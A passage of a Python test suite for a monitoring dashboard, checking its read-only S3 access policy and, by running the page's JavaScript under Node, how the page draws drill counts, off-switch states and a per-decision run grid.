def test_a_port_that_is_no_port_is_a_usage_error(port: str) -> None:
    out, err = io.StringIO(), io.StringIO()
    code = ithildin.main(["dashboard", "--port", port], out=out, err=err)
    assert code == ithildin.USAGE


def test_the_dashboards_session_can_only_read_and_list_its_bucket() -> None:
    policy = json.loads(ithildin._read_policy("b"))
    allowed = [s for s in policy["Statement"] if s["Effect"] == "Allow"]
    assert sorted(a for s in allowed for a in s["Action"]) == ["s3:GetObject", "s3:ListBucket"]
    assert {s["Resource"] for s in allowed} == {"arn:aws:s3:::b/*", "arn:aws:s3:::b"}
    # Every other action is denied outright, which no bucket's policy can grant past.
    deny, pages = [s for s in policy["Statement"] if s["Effect"] == "Deny"]
    assert deny == {
        "Effect": "Deny",
        "NotAction": ["s3:GetObject", "s3:ListBucket"],
        "Resource": "*",
    }
    # It may not read the broker's pages, the settings' whitelist among them, which are the
    # keys the stage roles' RefuseTheBrokersPages names.
    roles = (Path(__file__).parents[1] / "infra/modules/bootstrap/roles.tf").read_text()
    block = roles[roles.index('Sid    = "RefuseTheBrokersPages"') :]
    refused = re.findall(
        r'"\$\{local\.runs\}/\*/execution/([^"]+)"', block[: block.index("\n    ]")]
    )
    assert pages["Action"] == ["s3:GetObject"] and refused
    assert pages["Resource"] == [f"arn:aws:s3:::b/runs/*/execution/{page}" for page in refused]


# The page script's drill figure, run under Node with the page's own app.js. Each case hands
# tiles() an account's counts and records the drill tile's figure and its line beneath.
_TILES = r"""
const vm = require('vm'), fs = require('fs');
const src = fs.readFileSync(process.argv[1], 'utf8');
const cases = JSON.parse(fs.readFileSync(0, 'utf8'));
const el = () => ({attrs: {}, getAttribute() { return null; }, setAttribute() {},
  innerHTML: '', textContent: '', style: {}, classList: {toggle() {}},
  querySelectorAll() { return []; }});
const doc = {title: '', body: el(), getElementById: () => el(), addEventListener() {}};
const ctx = {document: doc, location: {search: '?t=x', hash: ''}, setInterval() {},
  setTimeout() {}, clearTimeout() {}, addEventListener() {}, URLSearchParams, Intl, Date,
  AbortController, innerWidth: 1000, navigator: {}, fetch: async () => { throw new Error(); }};
vm.createContext(ctx);
vm.runInContext(src, ctx);
const out = {};
for (const [name, c] of Object.entries(cases)) {
  ctx.c = c;
  const html = vm.runInContext('tiles(c)', ctx);
  const tile = html.split('<div class="tile">').find(t => t.includes('Drills held on the pin'));
  out[name] = {
    figure: tile.match(/<div class="fig-n">(.*?)<\/div>/)[1],
    line: tile.match(/<div class="s">(.*?)<\/div>/)[1],
  };
}
process.stdout.write(JSON.stringify(out));
"""


@pytest.mark.skipif(
    shutil.which("node") is None and not os.environ.get("CI"),
    reason="Node is not installed here, and CI runs it",
)
def test_the_page_marks_an_off_switch_that_stops_nothing_apart_from_one_that_does() -> None:
    row = {"strategy": "one", "state": "off", "runs": None, "named": True, "idle": False}
    said = "the next session runs it, and the run of <b>today</b> does not"
    account = {
        "switch": {"state": "clear"},
        "stop": {"state": "not fired", "known": True},
        "lease": {"state": "none"},
        "halts": {"open": []},
        "strategies": [
            row,
            {**row, "strategy": "two", "idle": True, "runs": "nothing runs it"},
            {**row, "strategy": "three", "state": "on", "runs": said},
            {**row, "strategy": "four", "named": False, "runs": "this checkout lists it nowhere"},
        ],
    }
    # The same page of Node's stand-ins as the drill figure's, with another panel drawn.
    start = _TILES.index("const out = {}")
    drawn = "ctx.c = cases; process.stdout.write(vm.runInContext('stops(c)', ctx));"
    ran = subprocess.run(
        ["node", "-e", _TILES[:start] + drawn, str(dashboard._PAGE / "app.js")],
        input=json.dumps(account),
        capture_output=True,
        text=True,
        timeout=30,
        check=True,
    )
    _, one, two, three, four = ran.stdout.split("<span>Strategy ")
    assert "Switched off" in one and "stops nothing" not in one
    assert "Off switch stored, stops nothing" in two and "Switched off" not in two
    assert "Off switch stored" in four and "Switched off" not in four
    assert "the run of &lt;b&gt;today&lt;/b&gt; does not" in three


def _drill_tile(held: int | None, other: int | None, total: int, pin: str = "stored") -> object:
    return {
        "tiles": {
            "halts": 0,
            "stop": "ok",
            "working": 0,
            "drills_held": held,
            "drills_other": other,
            "drills_total": total,
        },
        "stop": {"state": "not fired", "known": True},
        "orders": {"known": True, "items": []},
        "halts": {"missed": []},
        "drills": {"known": True},
        "pin": {"state": pin},
    }


@pytest.mark.skipif(
    shutil.which("node") is None and not os.environ.get("CI"),
    reason="Node is not installed here, and CI runs it",
)
def test_the_drill_figure_names_the_drills_that_held_on_another_release() -> None:
    cases = {
        "every drill on another release": _drill_tile(0, 4, 4),
        "some on the pin, some on another": _drill_tile(1, 2, 4),
        "one on another release": _drill_tile(2, 1, 4),
        "none on another release": _drill_tile(3, 0, 4),
        "no pin stored": _drill_tile(None, None, 4, pin="none"),
    }
    ran = subprocess.run(
        ["node", "-e", _TILES, str(dashboard._PAGE / "app.js")],
        input=json.dumps(cases),
        capture_output=True,
        text=True,
        timeout=30,
        check=True,
    )
    # The line keeps saying the count is of the drills with a record, since a gate's row with no
    # record here is missing from both counts.
    here = "of the drills with a record here"
    other = "more held on another release, which a gate does not count"
    assert json.loads(ran.stdout) == {
        "every drill on another release": {"figure": "0 of 4", "line": f"{here}, and 4 {other}"},
        "some on the pin, some on another": {"figure": "1 of 4", "line": f"{here}, and 2 {other}"},
        "one on another release": {"figure": "2 of 4", "line": f"{here}, and 1 {other}"},
        "none on another release": {"figure": "3 of 4", "line": here},
        "no pin stored": {"figure": "?", "line": "no pin is stored"},
    }


# The page script's run panel, run under Node with the page's own app.js. Each case hands grid()
# a run as health.json carries it, after any clicks on its squares, and records what the panel
# draws: the summary line, each decision's square and the stage grid of the decisions shown.
_GRID = r"""
const vm = require('vm'), fs = require('fs');
const src = fs.readFileSync(process.argv[1], 'utf8');
const cases = JSON.parse(fs.readFileSync(0, 'utf8'));
const el = () => ({attrs: {}, getAttribute() { return null; }, setAttribute() {},
  innerHTML: '', textContent: '', style: {}, classList: {toggle() {}},
  querySelectorAll() { return []; }});
const heard = {};
const doc = {title: '', body: el(), getElementById: () => el(),
  addEventListener(kind, f) { heard[kind] = f; }, querySelectorAll() { return []; }};
const ctx = {document: doc, location: {search: '?t=x', hash: ''}, setInterval() {},
  setTimeout() {}, clearTimeout() {}, addEventListener() {}, URLSearchParams, Intl, Date,
  AbortController, innerWidth: 1000, navigator: {}, fetch: async () => { throw new Error(); }};
vm.createContext(ctx);
vm.runInContext(src, ctx);
vm.runInContext('var renders = 0; render = () => { renders += 1; };', ctx);
const attr = (tag, name) => (tag.match(new RegExp(`${name}="([^"]*)"`)) || [])[1];
const squares = html => [...html.matchAll(/<button type="button"[^>]*>(.*?)<\/button>/g)].map(m => {
  const tag = m[0];
  return {
    state: attr(tag, 'class').replace(/^cell c-/, ''),
    open: attr(tag, 'aria-expanded') === 'true', dec: attr(tag, 'data-dec'),
    worst: attr(tag, 'data-worst'), label: attr(tag, 'aria-label'), tip: attr(tag, 'data-tip'),
    text: m[1].replace(/<[^>]*>/g, ''),
  };
});
// A click on a square, as the browser sends it, through the page's own click listener.
const click = sq => heard.click({target: {closest: q => q === 'button[data-dec]' ? {
  dataset: {dec: sq.dec, worst: sq.worst},
  getAttribute: k => k === 'aria-expanded' ? String(sq.open) : null} : null}});
const out = {};
for (const [name, c] of Object.entries(cases)) {
  ctx.c = c;
  vm.runInContext('CHOSEN.clear(); renders = 0;', ctx);
  let html = vm.runInContext('grid(c.account)', ctx);
  for (const step of c.steps || []) {
    if (step.click !== undefined) click(squares(html)[step.click]);
    if (step.then) ctx.c = {account: step.then};
    html = vm.runInContext('grid(c.account)', ctx);
  }
  const grid = html.split('<div class="grid"')[1] || '';
  const strip = html.match(/<div class="strip( dense)?">/);
  out[name] = {
    renders: vm.runInContext('renders', ctx),
    summary: html.match(/<p class="lead">(.*?)<\/p>/)[1],
    dense: Boolean(strip[1]),
    squares: squares(html).map(q => ({state: q.state, open: q.open, label: q.label, tip: q.tip,
      text: q.text})),
    heads: [...grid.matchAll(/<div class="h( hr)?" data-tip="([^"]*)"[^>]*>(.*?)<\/div>/g)]
      .map(m => [m[3], m[2]]),
    rows: [...grid.matchAll(/<div class="status-row">(.*?)<\/div>/g)].map(m => m[1]),
    key: [...html.matchAll(/<b class="c-(\w+)">(.*?)<\/b>(.*?)<\/span>/g)]
      .map(m => [m[1], m[2], m[3]]),
    cells: [...grid.matchAll(/<div class="cell c-(\w+)" data-tip="([^"]*)"[^>]*>(.*?)<\/div>/g)]
      .map(m => [m[1], m[2], m[3]]),
  };
}
process.stdout.write(JSON.stringify(out));
"""


def _decision(
    i: int, cells: dict[str, object], status: dict[str, object], step: int, start: datetime
) -> dict[str, object]:
    at = (start + timedelta(minutes=step * i)).strftime("%Y-%m-%dT%H:%M:%SZ")
    d: dict[str, object] = {"at": at, "cells": cells, "status": status}
    d["worst"] = health._worst(["data", "risk"], d)
    return d


def _run_panel(
    n: int,
    halted: int | None = None,
    unfinished: int | None = None,
    unread: int | None = None,
    start: datetime = datetime(2026, 12, 14, 15, 0),
    step: int = 1,
) -> dict[str, object]:
    """A run as health.json carries it, with each decision's worst state and the counts."""
    decisions = []
    for i in range(n):
        cells: dict[str, object] = {"data": {"state": "ok"}, "risk": {"state": "ok"}}
        status: dict[str, object] = {"state": "ok", "halted": []}
        if i == halted:
            cells["risk"] = {"state": "halt", "reason": "too large", "command": "ithildin x"}
            status = {"state": "halt", "halted": ["risk"]}
        if i == unfinished:
            del cells["risk"]
            status = {"state": "none"}
        if i == unread:
            status = {"state": "unread"}
        decisions.append(_decision(i, cells, status, step, start))
    counts = [
        {"state": s, "count": k}
        for s in ("halt", "unread", "wait", "ok")
        if (k := sum(d["worst"] == s for d in decisions))
    ]
    run = {"name": "r", "ended": "open", "plan": True, "stages": ["data", "risk"]}
    return {"account": "a1", "run": {**run, "decisions": decisions, "counts": counts}}


def _odd_states(status: dict[str, object] | None = None) -> dict[str, object]:
    """One decision whose stages, and by default its status, hold states health.py does not rank."""
    panel = _run_panel(1)
    cells = {"data": {"state": "held"}, "risk": {"state": "warn"}}
    at = datetime(2026, 12, 14, 15, 0)
    decision = _decision(0, cells, status or {"state": "later"}, 1, at)
    run = {**panel["run"], "decisions": [decision], "counts": [{"state": "unread", "count": 1}]}  # type: ignore[dict-item]
    return {**panel, "run": run}


def _grid(cases: dict[str, object]) -> dict[str, dict[str, object]]:
    ran = subprocess.run(
        ["node", "-e", _GRID, str(dashboard._PAGE / "app.js")],
        input=json.dumps(cases),
        capture_output=True,
        text=True,
        timeout=30,
        check=True,
        env={**os.environ, "TZ": "America/New_York", "LANG": "en_US.UTF-8"},
    )
    out: dict[str, dict[str, object]] = json.loads(ran.stdout)
    return out


_NODE = pytest.mark.skipif(
    shutil.which("node") is None and not os.environ.get("CI"),
    reason="Node is not installed here, and CI runs it",
)


def test_a_decisions_worst_state_ranks_a_halt_then_not_read_then_not_finished() -> None:
    stages = ["data", "risk"]

    def worst(cells: dict[str, str], status: str) -> str:
        decision = {
            "cells": {s: {"state": v} for s, v in cells.items()},
            "status": {"state": status},
        }
        return health._worst(stages, decision)

    assert worst({"data": "ok", "risk": "ok"}, "ok") == "ok"
    # Monitoring writes its status after the stages, so a status not stored yet is not finished.
    assert worst({"data": "ok", "risk": "ok"}, "none") == "wait"
    # A stage with no result is not finished, whatever monitoring says.
    assert worst({"data": "ok"}, "ok") == "wait"
    assert worst({"data": "unread", "risk": "ok"}, "none") == "unread"
    assert worst({"data": "ok", "risk": "halt"}, "unread") == "halt"
    assert worst({"data": "ok", "risk": "ok"}, "halt") == "halt"
    # A state added later reads as not read, never as stored.
    assert worst({"data": "held", "risk": "ok"}, "ok") == "unread"
    assert worst({"data": "ok", "risk": "ok"}, "later") == "unread"


def test_the_newest_run_carries_each_decisions_worst_state_and_the_counts() -> None:
    store, _ = base()
    stored, short, halted, unread = (DECISION + timedelta(minutes=m) for m in (-60, -40, -20, 0))
    for at in (stored, short, halted, unread):
        put(store, result_key("shadow", RUN, at, "data"), result("data", None))
    for at in (stored, unread):
        put(store, result_key("shadow", RUN, at, "risk"), result("risk", None))
    put(store, result_key("shadow", RUN, halted, "risk"), result("risk", record("too large")))
    # Each decision but the halted one carries monitoring's status that it succeeded, so the one
    # missing its risk result reads as not finished only through that missing stage.
    for at in (stored, short):
        monitored(store, MonitoringStatus(at, True, at, ()), decision=at)
    monitored(store, MonitoringStatus(unread, True, unread, ()), listed=b"other", decision=unread)
    run = shown(store)["run"]
    assert [d["worst"] for d in run["decisions"]] == ["ok", "wait", "halt", "unread"]
    assert run["counts"] == [
        {"state": "halt", "count": 1},
        {"state": "unread", "count": 1},
        {"state": "wait", "count": 1},
        {"state": "ok", "count": 1},
    ]


def test_only_the_newest_decision_halting_names_its_stages() -> None:
    def decision(cells: dict[str, object], status: dict[str, object]) -> dict[str, object]:
        # Every stored decision carries monitoring's own result beside the stages it watched.
        cells = {**cells, MONITORING_STAGE: {"state": "ok"}}
        d: dict[str, object] = {"at": "x", "cells": cells, "status": status}
        d["worst"] = health._worst(["data", MONITORING_STAGE, "risk"], d)
        return d

    halt = {"state": "halt", "reason": "too large", "command": "c"}
    ok = {"state": "ok"}
    stored = decision({"data": ok, "risk": ok}, {"state": "ok", "halted": []})
    halted = decision({"data": ok, "risk": halt}, {"state": "halt", "halted": ["risk"]})
    # Monitoring's status names a stage whose own result did not halt, and it is named too.
    named = decision({"data": halt, "risk": ok}, {"state": "halt", "halted": ["data", "risk"]})
    unread = decision({"data": ok, "risk": ok}, {"state": "unread"})
    run = lambda *ds: {"decisions": list(ds)}  # noqa: E731
    assert health._newest_halted(run(stored, halted)) == {
        "at": "x",
        "stages": ["risk"],
        "reason": "too large",
        "command": "c",
    }
    assert health._newest_halted(run(halted, stored)) is None
    assert health._newest_halted(run(stored, named)) == {
        "at": "x",
        "stages": ["data", "risk"],
        "reason": "too large",
        "command": "c",
    }
    # The reason comes from the stage that halted, whichever order the stages sort in.
    swapped = decision({"data": ok, "risk": halt}, {"state": "halt", "halted": ["data", "risk"]})
    assert health._newest_halted(run(stored, swapped)) == {
        "at": "x",
        "stages": ["data", "risk"],
        "reason": "too large",
        "command": "c",
    }
    # Monitoring saw a stage halt whose result this read could not read: no reason to quote.
    lost = decision(
        {"data": ok, "risk": {"state": "unread"}}, {"state": "halt", "halted": ["risk"]}
    )
    assert health._newest_halted(run(stored, lost)) == {
        "at": "x",
        "stages": ["risk"],
        "reason": None,
        "command": None,
    }
    # A result that could not be read is not a halt.
    assert health._newest_halted(run(stored, unread)) is None


def test_a_halt_whose_status_names_no_stage_says_so() -> None:
    store, _ = base()
    put(store, plan_key("shadow", RUN), stored_plan(RUN))
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    monitored(store, MonitoringStatus(DECISION, False, None, ()))
    got = shown(store)
    assert got["run"]["decisions"][0]["worst"] == "halt"
    assert got["run"]["counts"] == [{"state": "halt", "count": 1}]
    words = "The newest decision halted at a stage monitoring's status of it does not name"
    assert got["verdict"]["words"] == words
    assert any(n["what"] == words for n in got["needs"])


@_NODE
def test_the_run_shows_a_square_per_decision_and_the_stages_only_where_one_is_not_stored() -> None:
    every = "decisions stored at every stage, and monitoring&#39;s status of each."
    got = _grid(
        {
            "three stored": {"account": _run_panel(3)},
            "one stored": {"account": _run_panel(1)},
            "one halted": {"account": _run_panel(1, halted=0)},
            "states outside the four ranked": {"account": _odd_states()},
            "a halt naming no stage": {"account": _odd_states({"state": "halt", "halted": []})},
            "one of each": {"account": _run_panel(4, halted=1, unfinished=3, unread=2)},
            "sixty": {"account": _run_panel(60)},
            "sixty-one": {"account": _run_panel(61)},
            "a full day": {"account": _run_panel(18, step=20)},
            "past midnight": {
                "account": _run_panel(2, start=datetime(2026, 12, 14, 4, 40), step=20)
            },
        }
    )
    assert got["three stored"]["summary"] == f"All 3 {every}"
    assert got["one stored"]["summary"] == (
        "The one decision is stored at every stage, with monitoring&#39;s status of it."
    )
    assert got["one halted"]["summary"] == "1 decision: 1 halted."
    # A state outside the four health.py ranks draws as not read, as health.py ranks it.
    assert got["states outside the four ranked"]["cells"] == [
        ["unread", "Its result could not be read", "?"],
        ["unread", "Its result could not be read", "?"],
        ["unread", "Its status could not be read", "?"],
    ]
    assert got["a halt naming no stage"]["cells"][-1] == [
        "halt",
        "Halted at a stage it does not name",
        "■",
    ]
    assert got["one halted"]["key"] == [
        ["ok", "", "Stored at every stage"],
        ["wait", "…", "Not finished"],
        ["unread", "?", "Not read"],
        ["halt", "■", "Halted"],
    ]
    assert [(q["state"], q["open"]) for q in got["three stored"]["squares"]] == [
        ("ok hr", False),
        ("ok", False),
        ("ok", False),
    ]
    assert (got["three stored"]["rows"], got["three stored"]["cells"]) == ([], [])

    one = got["one of each"]
    assert one["summary"] == (
        "4 decisions: 1 halted, 1 not read, 1 not finished, 1 stored at every stage."
    )
    assert [(q["state"], q["open"], q["text"]) for q in one["squares"]] == [
        ("ok hr", False, "10:00"),
        ("halt", True, "10:01■"),
        ("unread", True, "10:02?"),
        ("wait", True, "10:03…"),
    ]
    assert [q["label"] for q in one["squares"]] == [
        "10:00, stored at every stage",
        "10:01, halted",
        "10:02, not read",
        "10:03, not finished",
    ]
    # A halted square's tip says why it halted and what to run, with the local and UTC times.
    assert one["squares"][1]["tip"] == (
        "Dec 14, 2026, 10:01, 2026-12-14 15:01:00 UTC, halted. risk: Halted: too large. "
        "ithildin x monitoring status: Halted at risk Click to hide its stages."
    )
    assert one["squares"][0]["tip"] == (
        "Dec 14, 2026, 10:00, 2026-12-14 15:00:00 UTC, stored at every stage. "
        "Click to show its stages."
    )
    assert one["heads"] == [
        ["10:01", "Dec 14, 2026, 10:01, 2026-12-14 15:01:00 UTC"],
        ["10:02", "Dec 14, 2026, 10:02, 2026-12-14 15:02:00 UTC"],
        ["10:03", "Dec 14, 2026, 10:03, 2026-12-14 15:03:00 UTC"],
    ]
    assert one["rows"] == ["data", "risk", "monitoring status"]
    stored = ["ok", "Stored, no halt", "✓"]
    assert one["cells"] == [
        stored, stored, stored,
        ["halt", "Halted: too large. ithildin x", "■"], stored, ["wait", "No result stored", "…"],
        ["halt", "Halted at risk", "■"],
        ["unread", "Its status could not be read", "?"],
        ["wait", "Monitoring has stored no status yet", "…"],
    ]  # fmt: skip

    # Past sixty decisions the squares carry no time, and their tips still name it.
    assert (got["sixty"]["dense"], got["sixty-one"]["dense"]) == (False, True)
    assert got["sixty"]["squares"][0]["text"] == "10:00"
    assert got["sixty-one"]["squares"][0]["text"] == ""
    assert got["sixty-one"]["squares"][0]["tip"].startswith("Dec 14, 2026, 10:00, ")

    # A full day shows each time alone in the reader's zone, with each whole hour marked, and a
    # time on another day than the run's first decision shows its date.
    day = [f"{10 + i // 3}:{i % 3 * 20:02d}" for i in range(18)]
    assert [q["text"] for q in got["a full day"]["squares"]] == day
    assert [q["state"].endswith(" hr") for q in got["a full day"]["squares"]] == [
        i % 3 == 0 for i in range(18)
    ]
    assert [q["text"] for q in got["past midnight"]["squares"]] == ["23:40", "Dec 14, 00:00"]


@_NODE
def test_a_click_shows_or_hides_a_decisions_stages_until_the_decision_reads_otherwise() -> None:
    running = _run_panel(2, unfinished=1)
    halted = _run_panel(2, halted=1)
    got = _grid(
        {
            "open a stored one": {"account": running, "steps": [{"click": 0}]},
            "and close it again": {"account": running, "steps": [{"click": 0}, {"click": 0}]},
            "close a running one": {"account": running, "steps": [{"click": 1}]},
            "it then halts": {"account": running, "steps": [{"click": 1}, {"then": halted}]},
            "close a halted one": {"account": halted, "steps": [{"click": 1}]},
            "it stays closed": {"account": halted, "steps": [{"click": 1}, {"then": halted}]},
        }
    )
    opened = {k: [q["open"] for q in v["squares"]] for k, v in got.items()}
    assert opened == {
        "open a stored one": [True, True],
        "and close it again": [False, True],
        "close a running one": [False, False],
        # A halt that arrives after a person closed the decision opens it again.
        "it then halts": [False, True],
        "close a halted one": [False, False],
        "it stays closed": [False, False],
    }
    assert [len(v["heads"]) for v in got.values()] == [2, 1, 0, 1, 0, 0]
    # Each click draws the page again, once.
    assert [v["renders"] for v in got.values()] == [1, 2, 1, 1, 1, 1]
